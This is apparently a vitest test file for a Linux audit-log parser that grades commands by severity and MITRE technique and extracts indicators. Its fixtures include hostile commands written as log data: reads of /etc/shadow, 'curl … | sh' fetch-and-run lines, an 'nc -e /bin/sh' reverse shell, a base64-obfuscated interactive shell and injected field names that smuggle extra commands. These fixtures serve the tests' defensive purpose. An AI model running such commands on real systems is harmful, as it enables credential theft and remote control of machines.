import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, it, expect } from "vitest";
import { foldRunNumbers } from "../../src/analysis/auditCommandRules.js";
import { parseAuditdLog } from "../../src/analysis/auditdImport.js";
import { stampLabelAddresses } from "../../src/analysis/labelAddressStamp.js";
import { AnalysisPipeline } from "../../src/analysis/pipeline.js";
import { StateStore } from "../../src/analysis/stateStore.js";
import { MockProvider } from "../../src/providers/provider.js";
import { CaseStore } from "../../src/storage/caseStore.js";
import { parseLoginEvent } from "../../src/analysis/loginGraph.js";
import { withAttackerRaise } from "../../src/analysis/attackerAddressRaise.js";
import { canonicalConformanceIssues } from "../../src/analysis/canonicalEvent.js";
import { groupDetections, renderGroupSuffix } from "../../src/analysis/synthGroup.js";
import { buildEvidenceGraph } from "../../src/analysis/evidenceGraph.js";
import { emptyState } from "../../src/analysis/stateTypes.js";
import { renderStructuredTags } from "../../src/analysis/synthEvidence.js";

describe("parseAuditdLog — execution (SYSCALL + EXECVE + PATH + PROCTITLE)", () => {
  // `cat /etc/shadow` — a single logical event spread across five records sharing serial 270.
  const log = [
    'type=SYSCALL msg=audit(1490451217.272:270): arch=c000003e syscall=59 success=yes exit=0 ppid=2270 pid=2271 auid=1000 uid=0 gid=0 tty=pts0 ses=3 comm="cat" exe="/usr/bin/cat" key="exec"',
    'type=EXECVE msg=audit(1490451217.272:270): argc=2 a0="cat" a1="/etc/shadow"',
    "type=PROCTITLE msg=audit(1490451217.272:270): proctitle=636174002F6574632F736861646F77",
    'type=PATH msg=audit(1490451217.272:270): item=0 name="/etc/shadow" inode=12345 dev=08:01 mode=0100640 ouid=0 ogid=0 nametype=NORMAL',
    'type=CWD msg=audit(1490451217.272:270): cwd="/root"',
  ].join("\n");

  it("collapses the five records into one EXECVE event at the audit() epoch", () => {
    const r = parseAuditdLog(log);
    expect(r.format).toBe("auditd");
    expect(r.total).toBe(1);
    expect(r.events).toHaveLength(1);
    const e = r.events[0];
    expect(e.description).toContain("Command executed (EXECVE)");
    expect(e.description).toContain("cat /etc/shadow");
    expect(e.timestamp).toBe("2017-03-25T14:13:37.272Z"); // epoch from msg=audit(secs.millis)
    expect(e.sources).toEqual(["auditd"]);
    expect(e.processName).toBe("cat");
  });

  it("bumps to Medium + T1003.008 because the command reads /etc/shadow", () => {
    const e = parseAuditdLog(log).events[0];
    expect(e.severity).toBe("Medium");
    // `cat` is not an interpreter, so the run alone earns no T1059; the shadow read still earns its own.
    expect(e.mitreTechniques).not.toContain("T1059");
    expect(e.mitreTechniques).toContain("T1003.008");
  });

  it("extracts file + process IOCs (exe, watched path, comm)", () => {
    const r = parseAuditdLog(log);
    const files = r.iocs.filter((i) => i.type === "file").map((i) => i.value);
    const procs = r.iocs.filter((i) => i.type === "process").map((i) => i.value);
    expect(files).toContain("/usr/bin/cat");
    expect(files).toContain("/etc/shadow");
    expect(procs).toContain("cat");
  });
});

describe("parseAuditdLog — USER_* records with a nested msg='…' blob", () => {
  it("parses the inner op/acct/addr/res and flags a failed SSH login (T1110)", () => {
    const log =
      "type=USER_LOGIN msg=audit(1490451300.123:300): pid=1027 uid=0 auid=4294967295 ses=4294967295 " +
      'msg=\'op=login acct="root" exe="/usr/sbin/sshd" hostname=evil.example addr=203.0.113.9 terminal=ssh res=failed\'';
    const r = parseAuditdLog(log);
    const e = r.events[0];
    expect(e.description).toContain("User login (USER_LOGIN)");
    expect(e.description).toContain("acct=root");
    expect(e.description).toContain("res=failed");
    expect(e.severity).toBe("Medium");
    expect(e.mitreTechniques).toContain("T1110");
    expect(e.srcIp).toBe("203.0.113.9");
    expect(r.iocs.find((i) => i.type === "ip")?.value).toBe("203.0.113.9");
    expect(r.iocs.find((i) => i.type === "domain")?.value).toBe("evil.example");
  });

  it("maps ADD_USER to High + T1136.001 (account creation persistence)", () => {
    const log =
      "type=ADD_USER msg=audit(1490451400.5:400): pid=1 uid=0 auid=1000 ses=3 " +
      "msg='op=adding-user id=1001 exe=\"/usr/sbin/useradd\" hostname=? addr=? terminal=pts/0 res=success'";
    const e = parseAuditdLog(log).events[0];
    expect(e.severity).toBe("High");
    expect(e.mitreTechniques).toContain("T1136.001");
    // The "?" placeholder host/addr must not become an IOC.
    expect(parseAuditdLog(log).iocs.filter((i) => i.type === "ip")).toHaveLength(0);
  });
});

describe("parseAuditdLog — SOCKADDR hex decode", () => {
  it("decodes an AF_INET saddr into the remote IP + port", () => {
    // family=AF_INET(0200) port=80(0050) addr=192.0.2.4(C0000204) + padding
    const log = [
      'type=SYSCALL msg=audit(1490451500.0:500): arch=c000003e syscall=42 success=yes comm="curl" exe="/usr/bin/curl"',
      "type=SOCKADDR msg=audit(1490451500.0:500): saddr=02000050C00002040000000000000000",
    ].join("\n");
    const r = parseAuditdLog(log);
    const e = r.events[0];
    expect([e.srcIp, e.dstIp]).toEqual([undefined, "192.0.2.4"]); // connect: the remote end (#4215)
    expect(e.port).toBe(80);
    expect(r.iocs.find((i) => i.type === "ip")?.value).toBe("192.0.2.4");
  });
});

describe("parseAuditdLog — ausearch separators + interpreted header", () => {
  it("ignores '----' record separators and 'time->' headers", () => {
    const log = [
      "----",
      "time->Sat Mar 25 13:53:37 2017",
      'type=USER_AUTH msg=audit(1490451217.000:600): pid=1 uid=0 msg=\'op=PAM:authentication acct="alice" exe="/usr/sbin/sshd" hostname=10.0.0.5 addr=10.0.0.5 terminal=ssh res=success\'',
      "----",
    ].join("\n");
    const r = parseAuditdLog(log);
    expect(r.format).toBe("auditd");
    expect(r.events).toHaveLength(1);
    expect(r.events[0].description).toContain("acct=alice");
  });
});

describe("parseAuditdLog — aureport tabular fallback", () => {
  it("keeps numbered aureport rows as Info evidence at their own time", () => {
    const report = [
      "Authentication Report",
      "============================================",
      "# date time acct host term exe success event",
      "============================================",
      "1. 04/13/2024 10:00:00 root 198.51.100.7 ssh /usr/sbin/sshd no 234",
    ].join("\n");
    const r = parseAuditdLog(report);
    expect(r.format).toBe("aureport");
    expect(r.events).toHaveLength(1);
    expect(r.events[0].description).toContain("aureport:");
    expect(r.events[0].timestamp).toBe("2024-04-13T10:00:00.000Z");
    expect(r.iocs.find((i) => i.type === "ip")?.value).toBe("198.51.100.7");
  });
});

describe("parseAuditdLog — edges", () => {
  it("returns empty for non-audit text", () => {
    const r = parseAuditdLog("just a plain log line\nanother line");
    expect(r.format).toBe("empty");
    expect(r.events).toHaveLength(0);
  });

  it("aggregates repeated identical events", () => {
    const mk = (serial: number, ts: number): string =>
      `type=SYSCALL msg=audit(${ts}.000:${serial}): comm="ls" exe="/usr/bin/ls" key="watch"\n` +
      `type=EXECVE msg=audit(${ts}.000:${serial}): argc=1 a0="ls"`;
    const r = parseAuditdLog([mk(1, 1490451000), mk(2, 1490451001)].join("\n"));
    expect(r.events).toHaveLength(1);
    expect(r.events[0].count).toBe(2);
  });

  it("keeps two records apart when they reuse a serial at a different time (serials reset on reboot)", () => {
    const text =
      `type=SYSCALL msg=audit(1490451000.000:42): comm="whoami" exe="/usr/bin/whoami"\n` +
      `type=SYSCALL msg=audit(1490459999.000:42): comm="uname" exe="/usr/bin/uname"`;
    const r = parseAuditdLog(text, { aggregate: false });
    expect(r.total).toBe(2);
    expect(r.events.some((e) => e.description.includes("uname"))).toBe(true);
  });
});

describe("parseAuditdLog — T1059 only for interpreters", () => {
  const exec = (exe: string, args: string[]) =>
    [
      `type=SYSCALL msg=audit(1490451300.100:300): arch=c000003e syscall=59 success=yes exit=0 ppid=1 pid=2 auid=1000 uid=1000 gid=1000 tty=pts0 ses=3 comm="x" exe="${exe}" key="exec"`,
      `type=EXECVE msg=audit(1490451300.100:300): argc=${args.length} ${args.map((a, i) => `a${i}="${a}"`).join(" ")}`,
    ].join("\n");

  it("tags a shell or script interpreter run with T1059", () => {
    for (const [exe, args] of [
      ["/bin/bash", ["bash", "-c", "id"]],
      ["/usr/bin/python3.11", ["python3.11", "script.py"]],
      ["/usr/bin/perl", ["perl", "-e", "1"]],
    ] as const) {
      const e = parseAuditdLog(exec(exe, [...args])).events[0];
      expect(e.mitreTechniques, exe).toContain("T1059");
    }
  });

  it("does not tag an ordinary program run", () => {
    for (const [exe, args] of [
      ["/usr/bin/ls", ["ls", "-l"]],
      ["/usr/bin/cat", ["cat", "notes.txt"]],
      ["/usr/sbin/cron", ["cron"]],
    ] as const) {
      const e = parseAuditdLog(exec(exe, [...args])).events[0];
      expect(e.mitreTechniques, exe).not.toContain("T1059");
    }
  });
});

describe("parseAuditdLog — AUOMS records (#2098)", () => {
  // AUOMS (Azure Monitor auditd) writes `audit(…)` with no `msg=` prefix, folds the process into one
  // record, and carries the command as `cmdline=` with inner quotes left unescaped. a0..a3 are raw
  // syscall pointers there, not argv.
  const ok =
    'type=AUOMS_EXECVE audit(1652292621.990:84143): SchemaVersion="1" node=host-a syscall=execve success=yes exit=0 a0=7fcd3bdfb8e0 a1=7fcd3027b7b0 ppid=1340 pid=17790 auid=4294967295 user=tomcat uid=1001 comm="bash" exe="/bin/bash" cwd="/" argc=3 cmdline="bash -c "{echo,d2hvYW1p}|{base64,-d}|{bash,-i}"" redactors= containerid=';
  const failed =
    'type=AUOMS_EXECVE audit(1652292621.986:84138): node=host-a syscall=execve success=no exit=-2 a0=7fcd3bdfb8e0 pid=17790 user=tomcat uid=1001 comm="http-nio-8080-e" exe="/usr/lib/jvm/java/bin/java" redactors= containerid=';

  it("parses a bare `type=AUOMS_EXECVE audit(…)` line as a command execution", () => {
    const r = parseAuditdLog(ok);
    expect(r.format).toBe("auditd");
    expect(r.events).toHaveLength(1);
    const e = r.events[0];
    expect(e.description).toContain("Command executed (AUOMS_EXECVE)");
    expect(e.description).toContain('bash -c "{echo,d2hvYW1p}|{base64,-d}|{bash,-i}"');
    expect(e.description).toContain("acct=tomcat");
    expect(e.description).not.toContain("7fcd3bdfb8e0");
    expect(e.timestamp).toBe("2022-05-11T18:10:21.990Z");
    expect(e.asset).toBe("host-a");
    expect(e.processName).toBe("bash");
  });

  it("keeps a failed exec (no cmdline) as its own event marked failed", () => {
    const r = parseAuditdLog([ok, failed].join("\n"));
    expect(r.total).toBe(2);
    const f = r.events.find((e) => e.description.includes("java"));
    expect(f?.description).toContain("res=failed");
  });
});

describe("parseAuditdLog — the whole command of a collector record (#4207)", () => {
  // The collector does not escape the command's own quotes, and writes `redactors=` straight after it.
  const LAYOUT = " redactors= containerid=";
  const record = (cmdline: string, { after = `"${LAYOUT}`, node = "node=db01 ", success = "yes" } = {}) =>
    `type=AUOMS_EXECVE audit(1764928800.123:7001): SchemaVersion="1" ${node}syscall=execve success=${success} exit=0 pid=10 user=root uid=0 comm="x" exe="/usr/bin/x" cmdline="${cmdline}${after}`;
  const one = (line: string) => parseAuditdLog(line).events[0];
  const SHADOW = String.raw`sh -c "echo \"start\" mode=fast; cat /etc/shadow > /tmp/s"`;

  it.each([
    [
      'docker run -e "GREETING=hello world" --name=web01 alpine sh -c "curl http://example.com/x | sh"',
      ["T1059.004", "T1105"],
    ],
    [SHADOW, ["T1003.008"]],
    ['bash -c "id" x=1 "nc -e /bin/sh 192.0.2.7 4444"', ["T1059.004", "T1571"]],
    // The collector's own field names, written inside the command to end it early.
    [String.raw`sh -c "echo \" redactors= containerid=; cat /etc/shadow"`, ["T1003.008"]],
  ])("stores and grades %s", (cmdline, techniques) => {
    const e = one(record(cmdline));
    expect(e.description).toContain(`cmd=${cmdline} @ db01`);
    expect(e.canonical?.process?.commandLine).toBe(cmdline);
    expect(e.severity).toBe("Medium");
    expect(e.mitreTechniques).toEqual(expect.arrayContaining(techniques));
  });

  it.each([
    ["the older layout, without redactors=", '" containerid='],
    ["the command as the last field", '"'],
    ["a quoted field between redactors= and containerid=", '" redactors= ocomm="x" containerid='],
    ["a record cut before the closing quote", ""],
  ])("reads the whole command from %s", (_layout, after) => {
    // Without its own last quote, so the closing quote of the field is the only one at the end.
    const cmdline = 'bash -c "echo hello" mode=fast; cat /etc/shadow';
    const e = one(record(cmdline, { after }));
    expect(e.canonical?.process?.commandLine).toBe(cmdline);
    expect(e.severity).toBe("Medium");
    expect(e.mitreTechniques).toContain("T1003.008");
  });

  it("does not read the words of a command as fields of the record", () => {
    const cmdline = 'bash -c "x" res=failed addr=198.51.100.9 hostname=evil.example.test key=k1';
    const { events, iocs } = parseAuditdLog(record(cmdline));
    expect(events[0].description).toBe(
      `auditd Command executed (AUOMS_EXECVE) — acct=root | cmd=${cmdline} @ db01`,
    );
    expect(events[0].canonical?.event.outcome).toBeUndefined();
    expect(events[0].srcIp).toBeUndefined();
    expect(events[0].canonical?.network).toBeUndefined();
    expect(iocs.map((i) => i.value)).not.toContain("198.51.100.9");
    expect(iocs.map((i) => i.value)).not.toContain("evil.example.test");
  });

  it("takes the machine from the record, never from the command", () => {
    const cmdline = 'sh -c "x" node=web02 "; id"';
    const unnamed = parseAuditdLog(record(cmdline, { node: "" }));
    expect(unnamed.events[0].asset).toBeUndefined();
    expect(unnamed.hostname).toBe("");
    expect(one(record(cmdline)).asset).toBe("db01");
  });

  it("keeps the record's own failed result", () => {
    const e = one(record('bash -c "x" success=yes', { success: "no" }));
    expect(e.description).toContain(" | res=failed");
    expect(e.canonical?.event.outcome).toBe("failed");
  });
});

describe("parseAuditdLog — the process title of a collector record without a command (#4219)", () => {
  // The collector writes the title without quotes, and only when the record has no command.
  const LAYOUT = " redactors= containerid=";
  const record = (
    title: string,
    { type = "AUOMS_EXECVE", success = "no", exe = "/usr/bin/x", node = "", after = LAYOUT, serial = 1 } = {},
  ) =>
    `type=${type} audit(1764928800.123:${serial}): SchemaVersion="1" ${node}success=${success} exit=-2 pid=10 user=root uid=0 comm="x" exe="${exe}" proctitle=${title}${after}`;
  const one = (line: string) => parseAuditdLog(line).events[0];
  const FAILED_START = "Program failed to start another program (AUOMS_EXECVE)";

  it.each([
    ["cat /etc/shadow", ["T1003.008"]],
    ['bash -c "curl http://example.com/x | sh"', ["T1059.004", "T1105"]],
  ])("stores and grades the whole title of a failed start: %s", (title, techniques) => {
    const e = one(record(title));
    expect(e.canonical?.process?.commandLine).toBe(title);
    expect(e.description).toBe(`auditd ${FAILED_START} — acct=root | cmd=${title} | res=failed`);
    expect(e.canonical?.event.outcome).toBe("failed");
    expect(e.severity).toBe("Medium");
    expect(e.mitreTechniques).toEqual(expect.arrayContaining(techniques));
  });

  it("stores and grades the whole title of a system-call record", () => {
    const e = one(record("cat /etc/shadow", { type: "AUOMS_SYSCALL", success: "yes" }));
    expect(e.description).toBe("auditd System call (AUOMS_SYSCALL) — acct=root | cmd=cat /etc/shadow");
    expect(e.severity).toBe("Medium");
    expect(e.mitreTechniques).toContain("T1003.008");
  });

  it("keeps two titles of one program in two rows", () => {
    const titles = ["python3 /srv/a.py", "python3 /srv/b.py"];
    const { events } = parseAuditdLog(titles.map((t, i) => record(t, { serial: i + 1 })).join("\n"));
    expect(events.map((e) => e.canonical?.process?.commandLine).sort()).toEqual(titles);
  });

  it("does not read the words of a title as fields of the record", () => {
    const title = "python3 run.py addr=198.51.100.9 hostname=evil.example.test node=web02 res=failed key=k1";
    const options = { type: "AUOMS_SYSCALL", success: "yes", exe: "/usr/bin/python3" };
    const { events, iocs, hostname } = parseAuditdLog(record(title, options));
    expect(events[0].description).toBe(`auditd System call (AUOMS_SYSCALL) — acct=root | cmd=${title}`);
    expect(events[0].asset).toBeUndefined();
    expect(hostname).toBe("");
    expect(events[0].srcIp).toBeUndefined();
    expect(events[0].canonical?.network).toBeUndefined();
    expect(events[0].canonical?.event.outcome).toBeUndefined();
    expect(iocs.map((i) => i.value)).not.toContain("198.51.100.9");
    expect(iocs.map((i) => i.value)).not.toContain("evil.example.test");
    expect(one(record(title, { ...options, node: "node=db01 " })).asset).toBe("db01");
  });

  it.each([
    ["the older layout, without redactors=", "cat /etc/shadow", " containerid="],
    ["a record with no field after the title", "cat /etc/shadow", ""],
    ["a title that holds the end names", 'cat /etc/shadow redactors= containerid= cmdline="x"', LAYOUT],
  ])("reads the whole title from %s", (_layout, title, after) => {
    const e = one(record(title, { after }));
    expect(e.canonical?.process?.commandLine).toBe(title);
    expect(e.severity).toBe("Medium");
    expect(e.description).toContain(FAILED_START);
  });

  it("keeps the command and the wording of a failed start that has its own command", () => {
    const e = one(record("").replace("proctitle=", 'cmdline="./tool proctitle=abc"'));
    expect(e.canonical?.process?.commandLine).toBe("./tool proctitle=abc");
    expect(e.description).toContain("Command executed (AUOMS_EXECVE)");
  });

  it("does not raise the title of cron housekeeping", () => {
    const title = '/bin/sh -c "cd / && run-parts --report /etc/cron.hourly"';
    const e = one(record(title, { exe: "/usr/bin/dash" }));
    expect(e.canonical?.process?.commandLine).toBe(title);
    expect(e.severity).toBe("Low");
    expect(e.mitreTechniques).not.toContain("T1053.003");
  });

  it("reads a title that is one quoted argument without its outer quotes", () => {
    expect(one(record('"my daemon"')).canonical?.process?.commandLine).toBe("my daemon");
  });

  it("names the program when a failed start has no title", () => {
    const e = one(record("").replace(" proctitle=", ""));
    expect(e.description).toBe(`auditd ${FAILED_START} — acct=root | exe=/usr/bin/x | res=failed`);
  });

  it.each([
    ["quoted", '"cat /etc/shadow"'],
    ["hex", "636174002F6574632F736861646F77"],
  ])("reads a raw PROCTITLE record as before: %s", (_form, value) => {
    const e = one(
      [
        'type=SYSCALL msg=audit(1764928800.123:9): syscall=59 success=no exit=-2 pid=10 uid=0 comm="cat" exe="/usr/bin/cat"',
        `type=PROCTITLE msg=audit(1764928800.123:9): proctitle=${value}`,
      ].join("\n"),
    );
    expect(e.canonical?.process?.commandLine).toBe("cat /etc/shadow");
    expect(e.description).not.toContain("Program failed to start");
  });
});

describe("parseAuditdLog — a leading node= prefix (#3369)", () => {
  const nodeLog = [
    'node=web-01.example.test type=SYSCALL msg=audit(1764928800.123:4567): arch=c000003e syscall=59 success=yes exit=0 pid=2271 uid=0 comm="curl" exe="/usr/bin/curl"',
    'node=web-01.example.test type=EXECVE msg=audit(1764928800.123:4567): argc=2 a0="curl" a1="http://evil.example.test"',
  ].join("\n");

  it("attributes the event and the file to the node", () => {
    const r = parseAuditdLog(nodeLog);
    expect(r.total).toBe(1);
    expect(r.hostname).toBe("web-01.example.test");
    const e = r.events[0];
    expect(e.description).toContain("curl http://evil.example.test");
    expect(e.description).toContain("@ web-01.example.test");
  });

  it("keeps each host's own node in an aggregated (audisp-remote) log, even on a shared stamp", () => {
    const log = [
      'node=web-01.example.test type=SYSCALL msg=audit(1764928800.123:4567): syscall=59 success=yes pid=10 uid=0 comm="curl" exe="/usr/bin/curl"',
      'node=web-01.example.test type=EXECVE msg=audit(1764928800.123:4567): argc=2 a0="curl" a1="http://evil.example.test"',
      'node=db-02.example.test type=SYSCALL msg=audit(1764928800.123:4567): syscall=59 success=yes pid=20 uid=0 comm="wget" exe="/usr/bin/wget"',
      'node=db-02.example.test type=EXECVE msg=audit(1764928800.123:4567): argc=2 a0="wget" a1="http://evil.example.test/x"',
    ].join("\n");
    const r = parseAuditdLog(log);
    expect(r.total).toBe(2);
    const curl = r.events.find((e) => e.description.includes("curl http"));
    const wget = r.events.find((e) => e.description.includes("wget http"));
    expect(curl?.description).toContain("@ web-01.example.test");
    expect(wget?.description).toContain("@ db-02.example.test");
  });

  it("a node= inside the record body (AUOMS) still wins over a leading one", () => {
    const log =
      'node=relay.example.test type=AUOMS_EXECVE audit(1652292621.990:84143): node=host-a syscall=execve success=yes pid=17790 user=tomcat uid=1001 comm="bash" exe="/bin/bash" cmdline="bash -c id"';
    expect(parseAuditdLog(log).hostname).toBe("host-a");
  });
});

describe("parseAuditdLog — hex values, the machine in the key and calm grades (#4164)", () => {
  let n = 9000;
  const exec = (args: string[], { exe = `/usr/bin/${args[0]}`, node = "db01" } = {}): string => {
    const stamp = `audit(1764928800.123:${n++})`;
    const shown = args.map((a, i) => `a${i}=${/[\s"]/.test(a) ? Buffer.from(a).toString("hex") : `"${a}"`}`);
    return [
      `node=${node} type=SYSCALL msg=${stamp}: syscall=59 success=yes pid=10 uid=0 comm="x" exe="${exe}"`,
      `node=${node} type=EXECVE msg=${stamp}: argc=${args.length} ${shown.join(" ")}`,
    ].join("\n");
  };
  const one = (line: string) => parseAuditdLog(line).events[0];

  it("shows numbers and hashes as they are and decodes encoded text", () => {
    const hash = "0123456789abcdef0123456789abcdef01234567";
    expect(one(exec(["tool", "22", "443", "2049", "2222", "5432", "8080", hash])).description).toContain(
      `cmd=tool 22 443 2049 2222 5432 8080 ${hash}`,
    );
    expect(one(exec(["sh", "-c", "echo caf\u00e9 > /srv/a b"])).description).toContain(
      "cmd=sh -c echo caf\u00e9 > /srv/a b",
    );
    // Not UTF-8, or with a control character: not text, so not decoded.
    for (const raw of ["ff20ff20", "1b5b20aa", "1b5b2041"])
      expect(one(exec(["tool", raw])).description).toContain(`cmd=tool ${raw}`);
  });

  it("gives one command on two machines two rows", () => {
    const r = parseAuditdLog(
      [exec(["id"], { node: "web-101" }), exec(["id"], { node: "web-102" })].join("\n"),
    );
    expect(r.events.map((e) => e.asset).sort()).toEqual(["web-101", "web-102"]);
  });

  it("gives two long commands with one beginning two rows", () => {
    const long = "x".repeat(500);
    const r = parseAuditdLog([exec(["tool", `${long}a`]), exec(["tool", `${long}b`])].join("\n"));
    expect(r.groups).toBe(2);
  });

  it.each([
    [["run-parts", "--report", "/etc/cron.hourly"], "/usr/bin/run-parts"],
    [["/bin/sh", "-c", "   cd / && run-parts --report /etc/cron.hourly"], "/usr/bin/dash"],
    [
      ["/bin/sh", "-c", "test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )"],
      "/usr/bin/dash",
    ],
    [
      ["/bin/sh", "-c", "test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }"],
      "/usr/bin/dash",
    ],
    [["/bin/sh", "-c", "run-parts --report /etc/cron.daily"], "/usr/bin/dash"],
    [["/bin/sh", "/etc/cron.daily/logrotate"], "/usr/bin/dash"],
    [["/bin/sh", "-e", "/etc/cron.daily/man-db"], "/usr/bin/dash"],
    [["systemctl", "start", "nginx.service"], "/usr/bin/systemctl"],
  ])("grades ordinary housekeeping Low: %j", (args, exe) => {
    const e = one(exec(args, { exe }));
    expect(e.severity).toBe("Low");
    expect(e.mitreTechniques).not.toContain("T1053.003");
  });

  it.each([
    [
      ["/bin/sh", "-c", "run-parts --report /etc/cron.daily; curl http://example.com/x | sh"],
      "/usr/bin/dash",
    ],
    [["run-parts", "--report", "/etc/cron.hourly"], "/tmp/run-parts"],
    [["sh", "-c", "echo x > /etc/cron.daily/job"], "/usr/bin/dash"],
    [["crontab", "-e"], "/usr/bin/crontab"],
    [["systemctl", "enable", "x.service"], "/usr/bin/systemctl"],
    [["systemctl", "start", "--now", "x.service"], "/usr/bin/systemctl"],
    [["sh", "-c", "systemctl start x; systemctl --now enable x"], "/usr/bin/dash"],
  ])("still raises %j", (args, exe) => {
    expect(one(exec(args, { exe })).severity).toBe("Medium");
  });

  // #4184: the Red Hat `run-parts` is a shell script that starts helper programs for every job.
  const HOURLY_JOB = "/etc/cron.hourly/0anacron";
  const AWK_TEXT =
    'progname {\n\t\t\t\t   print progname ":\\n"\n\t\t\t\t   progname="";\n\t\t\t       }\n\t\t\t       { print; }';
  it.each([
    [["/bin/bash", "-c", "run-parts /etc/cron.hourly"], "/usr/bin/bash"],
    [["/bin/sh", "-c", "nice run-parts /etc/cron.daily"], "/usr/bin/bash"],
    [["nice", "run-parts", "/etc/cron.daily"], "/usr/bin/nice"],
    [["/bin/bash", "/usr/bin/run-parts", "/etc/cron.weekly"], "/usr/bin/bash"],
    [["/bin/bash", "/bin/run-parts", "/etc/cron.hourly"], "/usr/bin/bash"],
    [["basename", HOURLY_JOB], "/usr/bin/basename"],
    [
      ["logger", "-p", "cron.notice", "-t", "run-parts[4410]", "(/etc/cron.hourly) starting 0anacron"],
      "/usr/bin/logger",
    ],
    [
      ["logger", "-p", "cron.notice", "-t", "run-parts[4410]", "(/etc/cron.hourly) finished 0anacron"],
      "/usr/bin/logger",
    ],
    [
      ["logger", "-i", "-p", "cron.notice", "-t", "run-parts", "(/etc/cron.daily) finished logrotate"],
      "/bin/logger",
    ],
    [
      ["logger", "-p", "cron.notice", "-t", "run-parts(/etc/cron.daily)[4410]", "starting man-db.cron"],
      "/usr/bin/logger",
    ],
    [
      ["logger", "-i", "-p", "cron.notice", "-t", "run-parts(/etc/cron.daily)", "finished man-db.cron"],
      "/usr/bin/logger",
    ],
    [["sed", `1i\\\n${HOURLY_JOB}:\\\n`], "/usr/bin/sed"],
    [["awk", "-v", `progname=${HOURLY_JOB}`, AWK_TEXT], "/usr/bin/gawk"],
    [["awk", "-v", `progname=${HOURLY_JOB}`, AWK_TEXT], "/bin/awk"],
    [["/bin/sh", HOURLY_JOB], "/usr/bin/bash"],
  ])("grades the Red Hat housekeeping run Low: %j", (args, exe) => {
    const e = one(exec(args, { exe }));
    expect(e.severity).toBe("Low");
    expect(e.mitreTechniques).not.toContain("T1053.003");
  });

  it.each([
    [["/bin/bash", "/tmp/run-parts", "/etc/cron.hourly"], "/usr/bin/bash"],
    [["/bin/bash", "run-parts", "/etc/cron.hourly"], "/usr/bin/bash"],
    [["nice", "run-parts", "/etc/cron.daily"], "/tmp/nice"],
    [["/tmp/nice", "run-parts", "/etc/cron.daily"], "/usr/bin/nice"],
    [["/bin/bash", "-c", "run-parts /etc/cron.hourly; curl http://example.com/x | sh"], "/usr/bin/bash"],
    [["run-parts", "/etc/cron.d"], "/usr/bin/run-parts"],
    [["cp", "x", "/etc/cron.hourly/job"], "/usr/bin/cp"],
    [["basename", HOURLY_JOB], "/tmp/basename"],
    [["basename", HOURLY_JOB], ""],
    [["basename", HOURLY_JOB, "/etc/cron.hourly/job"], "/usr/bin/basename"],
    [["sed", "-i", `1i\\\n${HOURLY_JOB}:\\\n`, "/etc/cron.hourly/job"], "/usr/bin/sed"],
    [["sed", `1i\\\n${HOURLY_JOB}:\\\n`], "/usr/bin/tee"],
    [["awk", "-v", `progname=${HOURLY_JOB}`, 'BEGIN { system("id") }'], "/usr/bin/gawk"],
    [
      [
        "logger",
        "-p",
        "cron.notice",
        "-t",
        "run-parts[4410]",
        "(/etc/cron.hourly) starting 0anacron; cp x /etc/cron.hourly/job",
      ],
      "/usr/bin/logger",
    ],
  ])("still raises %j run by %s", (args, exe) => {
    const e = one(exec(args, { exe }));
    expect(e.severity).toBe("Medium");
    expect(e.mitreTechniques).toContain("T1053.003");
  });

  it("counts the log lines of every housekeeping run in one row, in both spellings", () => {
    for (const [tag, text] of [
      ["run-parts[PID]", "(/etc/cron.hourly) starting 0anacron"],
      ["run-parts(/etc/cron.hourly)[PID]", "starting 0anacron"],
    ]) {
      const runs = ["4410", "5521"].map((pid) =>
        exec(["logger", "-p", "cron.notice", "-t", tag.replace("PID", pid), text]),
      );
      const { events } = parseAuditdLog(runs.join("\n"));
      expect(events).toHaveLength(1);
      expect(events[0]).toMatchObject({ severity: "Low", count: 2 });
    }
  });

  // #4197: the Azure Linux collector (AUOMS) keeps shell quotes around an argument that needs them.
  const auoms = (exe: string, cmdline: string): string =>
    `type=AUOMS_EXECVE audit(1764928800.123:${n++}): SchemaVersion="1" node=db01 syscall=execve success=yes exit=0 pid=10 user=root uid=0 comm="x" exe="${exe}" cmdline="${cmdline}" redactors= containerid=`;
  const quotedLogger = (pid: string): string =>
    `logger -p cron.notice -t run-parts[${pid}] "(/etc/cron.hourly) starting 0anacron"`;

  it.each([
    ["/usr/bin/dash", '/bin/sh -c "cd / && run-parts --report /etc/cron.hourly"'],
    ["/usr/bin/dash", '/bin/sh -c "   cd / && run-parts --report /etc/cron.hourly"'],
    [
      "/usr/bin/dash",
      '/bin/sh -c "test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )"',
    ],
    [
      "/usr/bin/dash",
      '/bin/sh -c "test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }"',
    ],
    ["/usr/bin/bash", '/bin/bash -c "run-parts /etc/cron.hourly"'],
    ["/usr/bin/bash", '/bin/sh -c "nice run-parts /etc/cron.daily"'],
    ["/usr/bin/logger", quotedLogger("4410")],
    ["/usr/bin/logger", 'logger -p cron.notice -t "run-parts(/etc/cron.daily)[4410]" "starting man-db.cron"'],
    ["/usr/bin/sed", String.raw`sed $'1i\\n/etc/cron.hourly/0anacron:\\n'`],
    [
      "/usr/bin/gawk",
      String.raw`awk -v progname=/etc/cron.hourly/0anacron $'progname {\n\t\t\t\t   print progname ":\n"\n\t\t\t\t   progname="";\n\t\t\t       }\n\t\t\t       { print; }'`,
    ],
  ])("grades housekeeping recorded with its shell quotes Low: %s %s", (exe, cmdline) => {
    const e = one(auoms(exe, cmdline));
    expect(e.severity).toBe("Low");
    expect(e.mitreTechniques).not.toContain("T1053.003");
    expect(e.description).toContain(cmdline); // the row shows the recorded quotes
  });

  it.each([
    ["/usr/bin/dash", '/bin/sh -c "run-parts --report /etc/cron.daily; curl http://example.com/x | sh"'],
    ["/usr/bin/dash", '/bin/sh -c "run-parts /etc/cron.hourly" "; id"'],
    ["/usr/bin/dash", String.raw`sh -c $'run-parts /etc/cron.hourly\ncp x /etc/cron.hourly/job'`],
    ["/usr/bin/dash", 'sh -c "echo x > /etc/cron.daily/job"'],
    ["/usr/bin/dash", '/bin/sh -c "/tmp/run-parts /etc/cron.hourly"'],
    ["/usr/bin/dash", String.raw`/bin/sh -c "run-parts /etc/cron.hourly\" k=v; id"`],
    [
      "/usr/bin/logger",
      'logger -p cron.notice -t run-parts[4410] "(/etc/cron.hourly) starting 0anacron; cp x /etc/cron.hourly/job"',
    ],
